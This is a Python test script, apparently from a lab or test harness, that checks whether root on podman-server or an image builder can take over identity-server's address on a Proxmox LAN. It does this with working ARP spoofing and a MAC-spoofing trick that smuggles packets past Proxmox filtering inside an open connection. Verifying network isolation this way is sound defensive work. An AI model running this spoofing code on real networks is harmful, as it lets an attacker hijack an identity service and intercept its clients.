#!/usr/bin/env python3
"""Runs inside the test VM: root on podman-server or the image builder tries to take
over identity-server's address. Prints who answers a LAN client at that address:
"identity" is right, "podman" or "builder" means the takeover worked.

  attack.py arp podman|builder   forged ARP replies
  attack.py mac podman|builder   identity-server's MAC address, smuggled out in packets
                                 of an open connection, which Proxmox accepts before
                                 it checks them
"""
import socket, struct, subprocess, sys, threading, time

VICTIM, VICTIM_MAC = "10.1.0.145", "bc:24:11:00:01:12"
CLIENT, CLIENT_MAC = "10.1.0.50", "02:00:00:00:00:50"
MODE, ATTACKER = sys.argv[1:]
OWN, OWN_MAC, TAP = {"podman": ("10.1.0.200", "bc:24:11:00:01:09", "tap109i0"),
                     "builder": ("10.1.0.27", "bc:24:11:00:01:11", "tap111i0")}[ATTACKER]

def run(command, check=True):
    return subprocess.run(command, shell=True, check=check, text=True, capture_output=True).stdout

def mac(text): return bytes.fromhex(text.replace(":", ""))

def checksum(data):
    if len(data) % 2: data += b"\0"
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16: total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF

def raw_socket():  # in the attacker's network namespace
    import ctypes
    with open(f"/run/netns/{ATTACKER}") as namespace:
        if ctypes.CDLL(None, use_errno=True).setns(namespace.fileno(), 0x40000000): raise OSError("setns")
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    sock.bind(("eth0", 0))
    return sock

def forged_arp():
    return (mac(CLIENT_MAC) + mac(OWN_MAC) + b"\x08\x06" + struct.pack("!HHBBH", 1, 0x800, 6, 4, 2)
            + mac(OWN_MAC) + socket.inet_aton(VICTIM) + mac(CLIENT_MAC) + socket.inet_aton(CLIENT))

def packet_of_open_connection(port):
    """A bare ACK of the attacker's own connection to the client, from the victim's MAC."""
    tcp = struct.pack("!HHIIBBHHH", port, 9000, 1, 1, 0x50, 0x10, 512, 0, 0)
    pseudo = socket.inet_aton(OWN) + socket.inet_aton(CLIENT) + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp)) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 1, 0, 64, 6, 0, socket.inet_aton(OWN), socket.inet_aton(CLIENT))
    ip = ip[:10] + struct.pack("!H", checksum(ip)) + ip[12:]
    return mac(CLIENT_MAC) + mac(VICTIM_MAC) + b"\x08\x00" + ip + tcp

helpers = []
run("ip -n client neigh flush all")
try:
    if MODE == "arp":
        run(f"ip -n {ATTACKER} addr add {VICTIM}/32 dev eth0")
        frame = forged_arp()
    else:
        helpers.append(subprocess.Popen("exec ip netns exec client socat -u TCP-LISTEN:9000,reuseaddr /dev/null", shell=True))
        time.sleep(0.3)
        helpers.append(subprocess.Popen(f"sleep 30 | ip netns exec {ATTACKER} socat -u - TCP:{CLIENT}:9000,sourceport=40009", shell=True))
        time.sleep(0.5)
        run(f"ip -n {ATTACKER} link add link eth0 name evil address {VICTIM_MAC} type macvlan mode bridge")
        run(f"ip -n {ATTACKER} addr add {VICTIM}/32 dev evil; ip -n {ATTACKER} link set evil up; ip -n {ATTACKER} route add {CLIENT}/32 dev evil src {VICTIM} table 9;"
            f"ip -n {ATTACKER} rule add from {VICTIM} table 9")
        frame = packet_of_open_connection(40009)

    stop = threading.Event()
    def flood():
        sock = raw_socket()
        while not stop.is_set():
            try: sock.send(frame)
            except OSError: pass
            time.sleep(0.0005)
    flooder = threading.Thread(target=flood); flooder.start()
    time.sleep(0.5)
    answers = []
    for _ in range(5):
        answer = run(f"timeout 2 ip netns exec client socat -T1 - TCP:{VICTIM}:443,connect-timeout=1", check=False).split()
        answers.append(answer[0] if answer else "nobody")
    stop.set(); flooder.join()
    print(ATTACKER if ATTACKER in answers else "identity" if "identity" in answers else "nobody", *answers)
finally:
    for helper in helpers: helper.kill()
    # Brackets, or pkill would find this very command line.
    for command in ("pkill -f 'sourceport=4000[9]'", "pkill -f 'LISTEN:900[0]'", f"ip -n {ATTACKER} rule del from {VICTIM} table 9",
                    f"ip -n {ATTACKER} link del evil", f"ip -n {ATTACKER} addr del {VICTIM}/32 dev eth0", "ip -n client neigh flush all"):
        run(command, check=False)
    # The forged packets taught the attacker's firewall bridge that the victim is
    # behind the attacker itself, which only cuts the attacker off from it. Last,
    # because the interface removed above may still send a packet.
    run(f"bridge fdb del {VICTIM_MAC} dev {TAP} master", check=False)
